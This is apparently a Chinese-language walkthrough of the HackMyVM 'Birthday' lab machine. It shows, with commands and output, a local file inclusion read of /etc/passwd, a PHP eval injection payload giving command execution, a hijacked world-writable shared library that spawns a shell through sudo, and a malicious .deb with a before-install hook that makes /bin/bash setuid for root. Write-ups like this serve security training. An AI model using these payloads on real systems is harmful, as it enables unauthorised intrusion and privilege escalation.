---
date: 2025-04-13T15:52:56+08:00
title : 'HackMyVM-Birthday'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
~ » nmap -sVC -O 192.168.31.63 -p 22,80 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-13 03:51 EDT
Nmap scan report for birthday (192.168.31.63)
Host is up (0.0013s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2 (protocol 2.0)
| ssh-hostkey:
|   256 dd:83:da:cb:45:d3:a8:ea:c6:be:19:03:45:76:43:8c (ECDSA)
|_  256 e5:5f:7f:25:aa:c0:18:04:c4:46:98:b3:5d:a5:2b:48 (ED25519)
80/tcp open  http    Apache httpd 2.4.57 ((Debian))
|_http-server-header: Apache/2.4.57 (Debian)
| http-title: Birthday
|_Requested resource was /index.php?event=birthday&date=3881678400
MAC Address: 08:00:27:5D:24:F2 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.53 seconds

~/workspace » curl 'http://birthday.hmv/index.php?event=birthday&date=birthday' -iv
* Host birthday.hmv:80 was resolved.
* IPv6: (none)
* IPv4: 192.168.31.63
*   Trying 192.168.31.63:80...
* Connected to birthday.hmv (192.168.31.63) port 80
* using HTTP/1.x
> GET /index.php?event=birthday&date=birthday HTTP/1.1
> Host: birthday.hmv
> User-Agent: curl/8.13.0-rc3
> Accept: */*
>
* Request completely sent off
< HTTP/1.1 302 Found
HTTP/1.1 302 Found
< Date: Sun, 13 Apr 2025 08:08:02 GMT
Date: Sun, 13 Apr 2025 08:08:02 GMT
< Server: Apache/2.4.57 (Debian)
Server: Apache/2.4.57 (Debian)
< Location: /birthday_party_program.php
Location: /birthday_party_program.php
< Content-Length: 1283
Content-Length: 1283
< Content-Type: text/html; charset=UTF-8
Content-Type: text/html; charset=UTF-8
<

<!DOCTYPE html>
<html>
<head>
    <title>Birthday</title>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Lato:wght@400;700&display=swap');
        @import url('https://fonts.googleapis.com/css2?family=Open+Sans:wght@400;700&display=swap');

        body {
            background: linear-gradient(90deg, #1e3c72 0%, #2a5298 100%);
            color: #FFF;
            font-family: 'Open Sans', sans-serif;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            height: 100vh;
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        h1 {
            font-size: 2.5em;
            font-family: 'Lato', sans-serif;
            color: #FFF;
            margin-bottom: 20px;
        }
        p {
            font-size: 1.2em;
            color: #FFF;
            text-align: justify;
        }
        .birthday-image {
            width: 300px;
            height: auto;
            margin-top: 30px;
            border-radius: 10px;
            box-shadow: 0px 10px 30px -5px rgba(0, 0, 0, 0.3);
        }
    </style>
</head>
<body>
        <img src="anniv.jpg" alt="Birthday Image" class="birthday-image">
</body>
</html>
* Connection #0 to host birthday.hmv left intact
```

只有这样的时候 302 进行跳转

![截图 1](assets/001.png)

这个地方有一个 url 跳转，我们尝试一下 LFI

![截图 2](assets/002.png)

```text
~/workspace » curl 'http://birthday.hmv/birthday_party_program.php?page=../../../../../etc/passwd'
<!DOCTYPE html>
<html>
<head>
    <title>Birthday Party Program</title>
    <style>
        body {
            background: linear-gradient(to right, #1e3c72, #2a5298, #ADD8E6);
            font-family: 'Poppins', sans-serif;
            color: #f3f3f3;
            margin: 0;
            padding: 20px;
            line-height: 1.6;
        }
        h1, h2 {
            color: #f3f3f3;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.5);
        }
        p, a {
            color: #f3f3f3;
            text-decoration: none;
        }
        ul {
            list-style-type: none;
            padding: 0;
        }
        li {
            margin: 20px 0;
            padding: 20px;
            border-radius: 10px;
            background: rgba(255,255,255,0.1);
            box-shadow: 2px 2px 15px rgba(0,0,0,0.2);
        }
        li .service {
            font-weight: bold;
            color: #f3f3f3;
            font-size: 1.2em;
        }
        li .description, li .thanks {
            display: block;
            margin: 5px 0;
        }
    </style>
</head>
<body>
    <h1>Welcome to our Birthday Party!</h1>
    <p>We have a fabulous program planned for you. Here's a sneak peak:</p>

    <h2>Program</h2>
    <ul>
        <li>
            <a class="service" href="#">Magic Show by Magician David</a>
            <span class="description">Get ready for a mind-bending experience as David, our seasoned magician, weaves a tapestry of tricks and illusions that will leave you spellbound. Prepare to question reality and embrace the surreal.</span>
            <span class="thanks">We extend our deepest gratitude to David for bringing a dash of magic to our party!</span>
        </li>
        <li>
            <a class="service" href="#">Concert by the local band 'The Blue Notes'</a>
            <span class="description">Feel the rhythm coursing through your veins as 'The Blue Notes', our local rockstars, take you on a melodious journey through time with their eclectic mix of retro classics and modern hits.</span>
            <span class="thanks">A big shout-out to 'The Blue Notes' for their musical extravaganza!</span>
        </li>
        <li>
            <a class="service" href="#">Event Decorations by 'Dream Events'</a>
            <span class="description">Be ready to step into a dream as 'Dream Events' transform the venue with their imaginative and beautiful decorations. Every corner will narrate a tale of its own, adding to the charm of the celebration.</span>
            <span class="thanks">Huge thanks to 'Dream Events' for making our dreams come true with their stunning decor!</span>

        </li>
        <li>
            <a class="service" href="#">Spectacular Fireworks display</a>
            <span class="description">Prepare to be dazzled by a spectacular symphony of light and sound. Our pyrotechnics team has choreographed a breathtaking display of fireworks, guaranteed to illuminate the night sky with its vivid hues.</span>
            <span class="thanks">Heartfelt thanks to our pyrotechnics team for adding a spark to our celebration!</span>
        </li>
        <li>
            <a class="service" href="#">Dance Performance by 'The Groove Makers'</a>
            <span class="description">'The Groove Makers', our sensational dance troupe, promise an energetic performance that will get your heart racing. Be ready to tap your feet and sway along!</span>
            <span class="thanks">A standing ovation to 'The Groove Makers' for their electrifying performance!</span>
        </li>
        <li>
            <a class="service" href="#">Photo Booth by 'Snap Moments'</a>
            <span class="description">'Snap Moments' is ready to capture your joyous moments with their innovative photo booth. Make memories and take them home in the form of vibrant pictures.</span>
            <span class="thanks">A big thank you to 'Snap Moments' for preserving our precious moments!</span>
        </li>
        <li>
            <a class="service" href="birthday_party_program.php?page=https://www.mcdonalds.com/">Buffet catered by 'Gourmet Delights'</a>
            <span class="description">'Gourmet Delights' have curated a gastronomic adventure that boasts of flavors from around the globe. Their experienced chefs guarantee a treat to your taste buds, ensuring no one leaves without a satisfied palate.</span>
            <span class="thanks">We can't thank 'Gourmet Delights' enough for tantalizing our taste buds with their culinary magic!</span>
        </li>
        <li>
            <a class="service" href="#">Dessert Bar by 'Sweet Treats'</a>
            <span class="description">End the evening on a sweet note at the dessert bar by 'Sweet Treats'. Their array of mouthwatering desserts promises a delightful sugar rush.</span>
            <span class="thanks">We are indebted to 'Sweet Treats' for their heavenly desserts!</span>
        </li>
        <li>
            <a class="service" href="#">DJ services by 'Beat Master'</a>
            <span class="description">'Beat Master', our skilled DJ, will ensure the dance floor stays alive. With a mix of the latest hits and timeless classics, you'll find it hard to resist joining the dance frenzy.</span>
            <span class="thanks">We extend our heartfelt gratitude to 'Beat Master' for keeping the party alive with their electrifying beats!</span>
        </li>
    </ul>
    <p>Calculate the number of days until your birthday <a href="birthday_calculator.php"><strong>here</strong></a>.</p>

    <p>Thank you all for being part of our special day!</p>


root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
avahi-autoipd:x:101:109:Avahi autoip daemon,,,:/var/lib/avahi-autoipd:/usr/sbin/nologin
sshd:x:102:65534::/run/sshd:/usr/sbin/nologin
chloe:x:1001:1001::/home/chloe:/bin/bash
distccd:x:103:65534::/nonexistent:/usr/sbin/nologin
bacula:x:104:112:Bacula:/var/lib/bacula:/usr/sbin/nologin
netdata:x:999:996::/var/lib/netdata:/bin/sh



</body>
</html>

~ » curl http://birthday.hmv/birthday_party_program.php?page=birthday_party_program.php
...
<?php
    if(isset($_GET['page'])) {
        $file = $_GET['page'];

        // Check if the file name contains "php://", "data://", "expect://", or "php://input"
        if (stripos($file, 'php://') !== false || stripos($file, 'data://') !== false || stripos($file, 'expect://') !== false || stripos($file, 'php://input') !== false) {
            echo "The file cannot be included as it may contain malicious content.";
        } else {
            // Check if the file exists or if it's a valid URL
            if (file_exists($file) || filter_var($file, FILTER_VALIDATE_URL)) {
                echo file_get_contents($file);
            } else {
                echo "The file does not exist or the URL is not valid.";
            }
        }
    }
?>
...

~ » curl http://birthday.hmv/birthday_party_program.php?page=index.php
...
    <?php
        $event = 'birthday';
        $date = 3881678400;

        if(!isset($_GET['event']) || !isset($_GET['date'])) {
            header("Location: /index.php?event=$event&date=$date");
            exit;
        }

        if($_GET['event'] === $event) {
            if(isset($_GET['date'])) {
                $date = $_GET['date'];
            }

            if($date == $event) {
            header("Location: /birthday_party_program.php");

            } else {
                echo '<h1>Birthday invitation</h1>';
            }
        }
    ?>
...
```

![截图 3](assets/003.png)

这里还有一个，我们再看一下

```text
~ » curl http://birthday.hmv/birthday_party_program.php?page=birthday_calculator.php
...
        <?php

            if (isset($_GET['dob'])) {
                $dob = addslashes($_GET['dob']);
                eval("\$dob = \"$dob\";");

                $now = new DateTime();
                $nextBirthday = new DateTime($dob);
                $nextBirthday->setDate($now->format('Y'), $nextBirthday->format('m'), $nextBirthday->format('d'));

                if($nextBirthday < $now) {
                    $nextBirthday->modify('+1 year');
                }

                $interval = $now->diff($nextBirthday);
                echo "<p>Your next birthday is in: ".$interval->days." days!</p>";
            }
        ?>
...
```

addslashes() 函数被用来给dob参数值中的单引号（’）、双引号（”）、反斜杠（\）和NULL字符添加反斜杠进行转义。

![截图 4](assets/004.png)

```text
http://birthday.hmv/birthday_calculator.php?dob=${system($_GET[0])}&0=id
```

addslashes 会对 ' " \ \0 等字符转义，但 $、{、}、(、) 等符号未被过滤。

![截图 5](assets/005.png)

```text
(remote) www-data@birthday.hmv:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@birthday.hmv:/var/www/html$ sudo -l
Matching Defaults entries for www-data on birthday:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User www-data may run the following commands on birthday:
    (chloe) NOPASSWD: /usr/bin/zodiac

(remote) www-data@birthday.hmv:/var/www/html$ file /usr/bin/zodiac
/usr/bin/zodiac: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=fbd2403465577d479902c56c08fd41b61fee3ee8, for GNU/Linux 3.2.0, not stripped
```

可以检查一下连接库

```text
(remote) www-data@birthday.hmv:/var/www/html$ ldd /usr/bin/zodiac
        linux-vdso.so.1 (0x00007ffd6bd18000)
        libzodiac.so => /lib/x86_64-linux-gnu/libzodiac.so (0x00007f140fa38000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f140f857000)
        /lib64/ld-linux-x86-64.so.2 (0x00007f140fa48000)

(remote) www-data@birthday.hmv:/var/www/html$ ls -la /lib/x86_64-linux-gnu/libzodiac.so
-rwxr-xrwx 1 root root 15096 Jul  6  2022 /lib/x86_64-linux-gnu/libzodiac.so
```

可以进行劫持

```text
(remote) www-data@birthday.hmv:/tmp$ cat 1.c
#include <stdio.h>
#include <stdlib.h>

int get_zodiac_sign(){
        system("/bin/bash");
}

(remote) www-data@birthday.hmv:/tmp$ gcc 1.c -shared -fPIC -o libzodiac.so
(remote) www-data@birthday.hmv:/tmp$ cat libzodiac.so > /lib/x86_64-linux-gnu/libzodiac.so

(remote) www-data@birthday.hmv:/tmp$ sudo -u chloe /usr/bin/zodiac
Please enter your birth month (1-12): 1
Please enter your birth day (1-31): 1
chloe@birthday:/tmp$ id
uid=1001(chloe) gid=1001(chloe) groups=1001(chloe)

chloe@birthday:~$ cat user.txt
c3323a392febd72b386922bd115850ce
```

![截图 6](assets/006.png)

```text
(remote) chloe@birthday.hmv:/home/chloe$ cat /opt/script.sh
#!/bin/bash

URL="http://ipv4.download.thinkbroadband.com/50MB.zip"

FILE="50MB.zip"

if [ -f "$FILE" ]; then
    rm "$FILE"
fi

START=$(date +%s.%N)
wget -O $FILE $URL
END=$(date +%s.%N)

DIFF=$(echo "$END - $START" | bc)

SIZE=$(du -b $FILE | cut -f1)
SPEED=$(echo "scale=2; ($SIZE*8/1000000)/$DIFF" | bc)

echo "Download speed : $SPEED Mbps"

rm "$FILE"
```

而且这个机器在不停的进行一些任务

![截图 7](assets/007.png)

还有一些安装的记录

```text
(remote) chloe@birthday.hmv:/opt/packages$ ls -la
total 3304
drwxr-xrwx  2 root root    4096 Jul  2  2023 .
drwxr-xr-x+ 3 root root    4096 Jul 14  2023 ..
-rw-r--r--  1 root root  489972 Jul  2  2023 abigail-doc_2.2-2_all.deb
-rw-r--r--  1 root root   33800 Jul  2  2023 airspy_1.0.10-2+b1_amd64.deb
-rw-r--r--  1 root root  159976 Jul  2  2023 aobook_1.0.3-3_amd64.deb
-rw-r--r--  1 root root 2654780 Jul  2  2023 auto-07p_0.9.2+dfsg-3+b3_amd64.deb
-rw-r--r--  1 root root   23892 Jul  2  2023 bacula-console_9.6.7-7_amd64.deb
```

ACLs赋权，为不同用户专门进行赋权，所以尽管都是同一个用户组的用户，在不一样的文件夹内权限仍然可以不一样，查看一下：

在Unix和Linux系统中，使用ls -l命令列出文件或目录的详细信息时，权限部分的末尾有时会看到一个加号（+）。这个加号表示该文件或目录具有额外的访问控制列表（Access Control Lists，简称ACLs）。

ACLs允许你为文件或目录设置比传统Unix/Linux权限（即所有者、组、其他用户的读、写、执行权限）更细粒度的访问控制。通过使用ACLs，你可以为特定的用户或用户组指定额外的权限，而无需更改文件或目录的所有者或所属组。

```text
(remote) chloe@birthday.hmv:/opt$ getfacl /opt
getfacl: Removing leading '/' from absolute path names
# file: opt
# owner: root
# group: root
user::rwx
user:www-data:---
group::r-x
mask::r-x
other::r-x

fpm/bin (main o) » sudo gem install stud
fpm (main o) » sudo gem install bundler
fpm (main o) » bundle install
fpm (main o) » sudo proxychains sudo bundle install
fpm/bin (main o) » TF=$(mktemp -d)
fpm/bin (main o) » echo 'chmod +s /bin/bash' > $TF/x.sh
fpm/bin (main o) » ./fpm -n x -s dir -t deb -a all --before-install $TF/x.sh .

chloe@birthday:~$ mv x_1.0_all.deb /opt/packages/abigail-doc_2.2-2_all.deb
mv : voulez-vous remplacer '/opt/packages/abigail-doc_2.2-2_all.deb' en outrepassant le mode 0644 (rw-r--r--) ? y

chloe@birthday:~$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1265648 23 avril  2023 /bin/bash

bash-5.2# cat root.txt
27ebd22f41640659d440a1b6ee0b0e09
```

原页链接（显示文字与地址不同）

```text
http://birthday.hmv/birthday_calculator.php?dob=$%7bsystem($_GET%5b0%5d)%7d&0=id
```
